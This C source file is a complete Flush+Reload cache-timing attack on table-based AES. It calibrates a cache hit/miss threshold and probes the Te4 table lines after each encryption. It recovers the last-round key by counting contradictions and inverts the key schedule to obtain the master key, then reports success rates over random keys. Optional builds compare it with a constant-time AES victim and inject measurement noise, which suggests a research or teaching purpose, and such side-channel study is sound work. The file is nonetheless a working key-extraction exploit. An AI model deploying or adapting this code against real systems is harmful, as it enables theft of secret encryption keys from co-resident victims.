#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <x86intrin.h>
#include "rijndael-alg-fst.h"
#ifdef CONST_TIME
#include "aes_ct.h"
#endif

/* ===========================================================================
 * Victim
 *
 * The victim owns the AES key: it expands the key once into a round-key
 * schedule and exposes exactly one entry point, encrypt(). Attacker code below
 * never reads `key`, `rk`, or `Nr`. The schedule is consulted only to score a
 * finished result, and the real key only at the very end of each attack.
 * (In -DVALIDATE builds the true round-10 key is also used, purely to measure
 *  how often a cache reading is wrong; it never steers the attack.)
 * ======================================================================== */
#define AES128_KEYBITS 128

static u32 rk[4 * (MAXNR + 1)];
static int Nr;

static void victim_set_key(const uint8_t key[16]) {
#ifdef CONST_TIME
    ct_setkey(key);
#else
    Nr = rijndaelKeySetupEnc(rk, key, AES128_KEYBITS);
#endif
}

void encrypt(const uint8_t plaintext[16], uint8_t ciphertext[16]) {
#ifdef CONST_TIME
    ct_encrypt(plaintext, ciphertext);        /* no T-table access */
#else
    rijndaelEncrypt(rk, Nr, plaintext, ciphertext);
#endif
}

/* ===========================================================================
 * Public AES knowledge the attacker is allowed to use
 * ======================================================================== */
static const uint8_t SBOX[256] = {
  0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
  0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
  0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
  0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
  0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
  0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
  0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
  0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
  0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
  0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
  0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
  0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
  0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
  0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
  0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
  0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16
};
static uint8_t INV_SBOX[256];   /* filled from SBOX at startup */

/* ===========================================================================
 * Flush+Reload primitives over the 16 cache lines of Te4
 * ======================================================================== */
#define LINE_BYTES  64
#define TE4_LINES   (int)(sizeof(Te4) / LINE_BYTES)   /* 1024/64 = 16 */

static const uint8_t *te4_line(int L) {
    return (const uint8_t *)Te4 + (size_t)L * LINE_BYTES;
}

static inline uint64_t timed_load(const uint8_t *addr) {
    unsigned aux;
    _mm_mfence();
    uint64_t t0 = __rdtscp(&aux);
    _mm_lfence();
    volatile uint8_t v = *addr; (void)v;
    uint64_t t1 = __rdtscp(&aux);
    _mm_lfence();
    return t1 - t0;
}

static void flush_te4(void) {
    for (int L = 0; L < TE4_LINES; L++)
        _mm_clflush(te4_line(L));
    _mm_mfence();
}

/* Warm the rdtscp/fence/load code path on a non-Te4 byte, so the first real
 * line measured is not charged a cold-path penalty and misread as a miss. */
static void warm_timing(void) {
    static volatile uint8_t warm;
    for (int w = 0; w < 3; w++) { uint64_t d = timed_load((const uint8_t *)&warm); (void)d; }
}

/* Fisher-Yates shuffle of the probe order, so a stride prefetcher cannot
 * always pull line L+1 in while line L is being timed. */
static void shuffle(int *order, int n) {
#ifndef NOSHUFFLE
    for (int i = n - 1; i > 0; i--) { int j = rand() % (i + 1); int t = order[i]; order[i] = order[j]; order[j] = t; }
#else
    (void)order; (void)n;   /* NOSHUFFLE: keep natural 0..15 order (prefetcher bait) */
#endif
}

/* Probe every line in `order`, store latency indexed by real line number. */
static void probe_lines(const int *order, uint64_t times[TE4_LINES]) {
    warm_timing();
    for (int k = 0; k < TE4_LINES; k++) {
        int L = order[k];
        times[L] = timed_load(te4_line(L));
    }
}

/* ===========================================================================
 * Calibration, performed in the SAME probe path the attack uses
 *
 * No encryption and no key: flush all lines, re-touch a known half (they
 * become hits), then run the real shuffled+warmed probe. Even lines are the
 * hit samples, odd lines the miss samples. The threshold is set from the gap.
 * ======================================================================== */
#ifndef CAL_SAMPLES
#define CAL_SAMPLES 200
#endif

static uint64_t calibrate_threshold(void) {
    uint32_t hmin = ~0u, hmax = 0, mmin = ~0u, mmax = 0;
    uint64_t hsum = 0, msum = 0; long hn = 0, mn = 0;
    uint32_t gmin = ~0u, gmax = 0;
    int hc[64] = {0}, mc[64] = {0};
    uint32_t hs[CAL_SAMPLES * 8], ms[CAL_SAMPLES * 8]; long hi = 0, mi = 0;

    int order[TE4_LINES];
    for (int i = 0; i < TE4_LINES; i++) order[i] = i;

    for (int s = 0; s < CAL_SAMPLES; s++) {
        flush_te4();
        for (int L = 0; L < TE4_LINES; L += 2) { volatile uint8_t v = *te4_line(L); (void)v; } /* hits */
        _mm_mfence();
        shuffle(order, TE4_LINES);
        uint64_t times[TE4_LINES];
        probe_lines(order, times);
        for (int L = 0; L < TE4_LINES; L++) {
            uint32_t t = (uint32_t)times[L];
            if ((L & 1) == 0) { hs[hi++] = t; hsum += t; hn++; if (t < hmin) hmin = t; if (t > hmax) hmax = t; }
            else              { ms[mi++] = t; msum += t; mn++; if (t < mmin) mmin = t; if (t > mmax) mmax = t; }
        }
    }
    gmin = (hmin < mmin) ? hmin : mmin;
    gmax = (hmax > mmax) ? hmax : mmax;

    const int B = 20;
    uint32_t span = (gmax > gmin) ? (gmax - gmin) : 1;
    uint32_t width = (span + B - 1) / B; if (width == 0) width = 1;
    for (long i = 0; i < hi; i++) { int b = (hs[i] - gmin) / width; if (b >= B) b = B - 1; hc[b]++; }
    for (long i = 0; i < mi; i++) { int b = (ms[i] - gmin) / width; if (b >= B) b = B - 1; mc[b]++; }

    printf("[calibrate] in-probe path, %ld hit / %ld miss samples; cycles per reload\n", hn, mn);
    printf("            hit : min %u  max %u  mean %llu\n", hmin, hmax, (unsigned long long)(hsum / (hn ? hn : 1)));
    printf("            miss: min %u  max %u  mean %llu\n", mmin, mmax, (unsigned long long)(msum / (mn ? mn : 1)));
    for (int b = 0; b < B; b++) {
        if (!hc[b] && !mc[b]) continue;
        printf("  %5u..%-5u | H%-5d %.*s\n", gmin + b * width, gmin + (b + 1) * width - 1,
               hc[b], hc[b] > 40 ? 40 : hc[b], "########################################");
        printf("               | M%-5d %.*s\n", mc[b], mc[b] > 40 ? 40 : mc[b], "########################################");
    }

    uint64_t thr;
    if (hmax < mmin) {
        thr = ((uint64_t)hmax + mmin) / 2;
        printf("[calibrate] clean gap: hit_max %u < miss_min %u -> threshold %llu\n", hmax, mmin, (unsigned long long)thr);
    } else {
        thr = ((hsum / (hn ? hn : 1)) + (msum / (mn ? mn : 1))) / 2;
        printf("[calibrate] WARNING overlap (hit_max %u >= miss_min %u); mean midpoint -> threshold %llu\n",
               hmax, mmin, (unsigned long long)thr);
    }
    return thr;
}

/* ===========================================================================
 * Last-round (Te4) attack by contradiction counting
 *
 * score[j][k] counts encryptions whose cache reading contradicts candidate k
 * for round-10 key byte j (its implied Te4 line read as a miss). The true key
 * is contradicted only by a misread, so it keeps the lowest score. We take the
 * per-byte minimum, stopping once the runner-up trails by MARGIN. Unlike hard
 * exclusion, a handful of misreads no longer destroys the true key.
 * ======================================================================== */
#ifndef MAX_ENC
#define MAX_ENC 150
#endif
#ifndef MIN_ENC
#define MIN_ENC 10
#endif
#ifndef MARGIN
#define MARGIN 5
#endif

/* Validation meters (only touched when truth_r10 != NULL). */
static long v_probes, v_false_miss, v_false_hit;
static uint32_t v_touched_max, v_untouched_min;

static int all_confident(uint16_t score[16][256], uint8_t recovered[16]) {
    for (int j = 0; j < 16; j++) {
        int m1 = 0x7fffffff, m2 = 0x7fffffff, arg = 0;
        for (int k = 0; k < 256; k++) {
            int s = score[j][k];
            if (s < m1) { m2 = m1; m1 = s; arg = k; }
            else if (s < m2) { m2 = s; }
        }
        recovered[j] = (uint8_t)arg;
        if (m2 - m1 < MARGIN) return 0;
    }
    return 1;
}

static uint16_t g_score[16][256];
static long g_total_hits, g_total_probes;   /* campaign-wide cache-signal meter */

#ifdef INJECT
/* Noise demo. A parallel hard-exclusion scorer is run on the SAME readings as
 * the counter, so the two can be compared head to head. INJECT is a per-mil
 * chance of flipping a measured hit to a miss (a false-miss), standing in for
 * the noise real hardware has and gem5 SE mode does not. One false-miss crosses
 * the true guess out permanently under exclusion; the counter only gives it one
 * extra contradiction. */
static uint8_t g_alive[16][256];
static uint8_t g_excl_r10[16];
static int g_excl_decided;   /* 1 iff every byte ended with exactly one survivor */
#endif

static int run_attack(uint64_t threshold, uint8_t recovered[16], const uint8_t *truth_r10) {
    memset(g_score, 0, sizeof g_score);
#ifdef INJECT
    memset(g_alive, 1, sizeof g_alive);
#endif
    int order[TE4_LINES];
    for (int i = 0; i < TE4_LINES; i++) order[i] = i;

    int enc;
    for (enc = 1; enc <= MAX_ENC; enc++) {
        uint8_t pt[16], ct[16];
        for (int i = 0; i < 16; i++) pt[i] = (uint8_t)rand();

        shuffle(order, TE4_LINES);
        flush_te4();
        encrypt(pt, ct);
        uint64_t times[TE4_LINES];
        probe_lines(order, times);

        int miss[TE4_LINES];
        for (int L = 0; L < TE4_LINES; L++) {
            miss[L] = (times[L] >= threshold);
#ifdef INJECT
            if (!miss[L] && (rand() % 1000) < INJECT) miss[L] = 1;   /* inject a false-miss */
#endif
            g_total_probes++;
            if (!miss[L]) g_total_hits++;
        }

        if (truth_r10) {                       /* validation accounting only */
            int touched[TE4_LINES] = {0};
            for (int j = 0; j < 16; j++)
                touched[INV_SBOX[ct[j] ^ truth_r10[j]] >> 4] = 1;
            for (int L = 0; L < TE4_LINES; L++) {
                v_probes++;
                if (touched[L]) { if ((uint32_t)times[L] > v_touched_max) v_touched_max = (uint32_t)times[L]; if (miss[L]) v_false_miss++; }
                else            { if ((uint32_t)times[L] < v_untouched_min) v_untouched_min = (uint32_t)times[L]; if (!miss[L]) v_false_hit++; }
            }
        }

        for (int L = 0; L < TE4_LINES; L++) {
            if (!miss[L]) continue;             /* a miss contradicts its candidates */
            for (int x = L * 16; x < L * 16 + 16; x++) {
                uint8_t sx = SBOX[x];
                for (int j = 0; j < 16; j++) {
                    g_score[j][(uint8_t)(ct[j] ^ sx)]++;
#ifdef INJECT
                    g_alive[j][(uint8_t)(ct[j] ^ sx)] = 0;   /* exclusion: one strike and out */
#endif
                }
            }
        }

        if (enc >= MIN_ENC && all_confident(g_score, recovered)) break;
    }
    all_confident(g_score, recovered);          /* fill recovered[] even at cap */
#ifdef INJECT
    g_excl_decided = 1;                          /* resolve the exclusion scorer */
    for (int j = 0; j < 16; j++) {
        int alive = 0, last = 0;
        for (int k = 0; k < 256; k++) if (g_alive[j][k]) { alive++; last = k; }
        g_excl_r10[j] = (uint8_t)(alive ? last : 0);
        if (alive != 1) g_excl_decided = 0;      /* 0 survivors = key killed; >1 = undecided */
    }
#endif
    return enc;
}

/* ===========================================================================
 * Key-schedule inversion: round-10 key -> master key (public S-box + Rcon)
 * ======================================================================== */
static uint32_t rotword(uint32_t w) { return (w << 8) | (w >> 24); }
static uint32_t subword(uint32_t w) {
    return ((uint32_t)SBOX[(w >> 24) & 0xff] << 24) | ((uint32_t)SBOX[(w >> 16) & 0xff] << 16)
         | ((uint32_t)SBOX[(w >>  8) & 0xff] <<  8) | ((uint32_t)SBOX[(w      ) & 0xff]);
}
static void invert_key_schedule(const uint8_t k10[16], uint8_t master[16]) {
    static const uint32_t rcon[11] = {
        0, 0x01000000, 0x02000000, 0x04000000, 0x08000000, 0x10000000,
        0x20000000, 0x40000000, 0x80000000, 0x1b000000, 0x36000000
    };
    uint32_t w[4];
    for (int i = 0; i < 4; i++)
        w[i] = ((uint32_t)k10[4*i] << 24) | ((uint32_t)k10[4*i+1] << 16)
             | ((uint32_t)k10[4*i+2] << 8) | ((uint32_t)k10[4*i+3]);
    for (int r = 10; r >= 1; r--) {
        uint32_t cur[4];
        cur[3] = w[3] ^ w[2];
        cur[2] = w[2] ^ w[1];
        cur[1] = w[1] ^ w[0];
        cur[0] = w[0] ^ subword(rotword(cur[3])) ^ rcon[r];
        w[0] = cur[0]; w[1] = cur[1]; w[2] = cur[2]; w[3] = cur[3];
    }
    for (int i = 0; i < 4; i++) {
        master[4*i+0] = (w[i] >> 24) & 0xff; master[4*i+1] = (w[i] >> 16) & 0xff;
        master[4*i+2] = (w[i] >>  8) & 0xff; master[4*i+3] = (w[i]      ) & 0xff;
    }
}

/* End check only: read the schedule to extract the true round-10 key. */
static void true_round10_key(uint8_t out[16]) {
    for (int w = 0; w < 4; w++) {
        u32 word = rk[4 * Nr + w];
        out[4*w+0] = (word >> 24) & 0xff; out[4*w+1] = (word >> 16) & 0xff;
        out[4*w+2] = (word >>  8) & 0xff; out[4*w+3] = (word      ) & 0xff;
    }
}

static void print_hex(const char *label, const uint8_t *b, int n) {
    printf("%s", label);
    for (int i = 0; i < n; i++) printf("%02x", b[i]);
    printf("\n");
}

/* ======================================================================== */
#ifndef SEED
#define SEED 0xC0FFEE
#endif
#ifndef NKEYS
#define NKEYS 25
#endif

int main(void) {
    for (int x = 0; x < 256; x++) INV_SBOX[SBOX[x]] = (uint8_t)x;

    {   /* FIPS-197 cipher + schedule-inversion self-checks. */
        const uint8_t k[16]  = {0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f};
        const uint8_t pt[16] = {0x00,0x11,0x22,0x33,0x44,0x55,0x66,0x77,0x88,0x99,0xaa,0xbb,0xcc,0xdd,0xee,0xff};
        const uint8_t ex[16] = {0x69,0xc4,0xe0,0xd8,0x6a,0x7b,0x04,0x30,0xd8,0xcd,0xb7,0x80,0x70,0xb4,0xc5,0x5a};
        uint8_t ct[16];
        victim_set_key(k); encrypt(pt, ct);
        print_hex("[kat] ciphertext: ", ct, 16);
        printf("[kat] FIPS-197 encrypt:   %s\n", memcmp(ct, ex, 16) ? "FAIL" : "PASS");
#ifdef CONST_TIME
        int sbok = 1; for (int x = 0; x < 256; x++) if (ct_sbox((uint8_t)x) != SBOX[x]) sbok = 0;
        printf("[kat] ct S-box (256):     %s\n", sbok ? "PASS" : "FAIL");
        printf("[kat] victim: CONSTANT-TIME AES (no T-table lookups)\n\n");
#else
        uint8_t r10[16], m[16];
        true_round10_key(r10); invert_key_schedule(r10, m);
        printf("[kat] schedule inversion: %s\n\n", memcmp(m, k, 16) ? "FAIL" : "PASS");
#endif
    }
    for (int x = 0; x < 256; x++)
        if (SBOX[x] != (uint8_t)Te4[x]) { printf("S-box/Te4 mismatch\n"); return 2; }

    srand(SEED);
    uint64_t threshold = calibrate_threshold();
    v_untouched_min = ~0u;

    printf("\n[campaign] %d random keys, seed 0x%x\n", NKEYS, (unsigned)SEED);
    printf("  key | enc | recovered master key             | result\n");
    printf("  ----+-----+----------------------------------+-------\n");

    int successes = 0, encs[NKEYS];
#ifdef INJECT
    int successes_excl = 0;
#endif
    for (int t = 0; t < NKEYS; t++) {
        uint8_t secret[16];
        for (int i = 0; i < 16; i++) secret[i] = (uint8_t)rand();
        victim_set_key(secret);

        uint8_t r10[16], master[16];
#ifdef VALIDATE
        uint8_t truth[16]; true_round10_key(truth);
        int e = run_attack(threshold, r10, truth);
#else
        int e = run_attack(threshold, r10, NULL);
#endif
        invert_key_schedule(r10, master);
        int ok = (memcmp(master, secret, 16) == 0);   /* real key used here only */
        encs[t] = e; if (ok) successes++;
#ifdef INJECT
        uint8_t excl_master[16];
        invert_key_schedule(g_excl_r10, excl_master);
        int ok_excl = (g_excl_decided && memcmp(excl_master, secret, 16) == 0);
        if (ok_excl) successes_excl++;
#endif
        printf("  %3d | %3d | ", t, e);
        for (int i = 0; i < 16; i++) printf("%02x", master[i]);
#ifdef INJECT
        printf(" | count %s / excl %s\n", ok ? "OK  " : "FAIL", ok_excl ? "OK" : "FAIL");
#else
        printf(" | %s\n", ok ? "OK" : "FAIL");
#endif
    }

    int mn = encs[0], mx = encs[0], sum = 0, tmp[NKEYS];
    for (int t = 0; t < NKEYS; t++) { sum += encs[t]; if (encs[t] < mn) mn = encs[t]; if (encs[t] > mx) mx = encs[t]; }
    memcpy(tmp, encs, sizeof tmp);
    for (int a = 0; a < NKEYS; a++) for (int b = a + 1; b < NKEYS; b++) if (tmp[b] < tmp[a]) { int z = tmp[a]; tmp[a] = tmp[b]; tmp[b] = z; }

    printf("\n[summary] success rate: %d/%d (%d.%d%%)\n", successes, NKEYS,
           (100 * successes) / NKEYS, (1000 * successes / NKEYS) % 10);
    printf("[summary] encryptions per key: min %d  median %d  mean %d.%d  max %d\n",
           mn, tmp[NKEYS / 2], sum / NKEYS, (10 * sum / NKEYS) % 10, mx);
    printf("[summary] cache signal: %ld hits in %ld line probes (%ld%%)\n",
           g_total_hits, g_total_probes, g_total_probes ? (100 * g_total_hits / g_total_probes) : 0);
#ifdef VALIDATE
    printf("[validate] line probes: %ld  false-miss (touched read as miss): %ld  false-hit: %ld\n",
           v_probes, v_false_miss, v_false_hit);
    printf("[validate] touched max %u cyc, untouched min %u cyc, threshold %llu\n",
           v_touched_max, v_untouched_min, (unsigned long long)threshold);
#endif
#ifdef INJECT
    printf("[inject] injected false-miss rate: %d per 1000 hit reads\n", (int)INJECT);
    printf("[inject] counting  recovers %d/%d keys\n", successes, NKEYS);
    printf("[inject] exclusion recovers %d/%d keys (one false-miss kills a byte)\n", successes_excl, NKEYS);
#endif
    return successes == NKEYS ? 0 : 1;
}
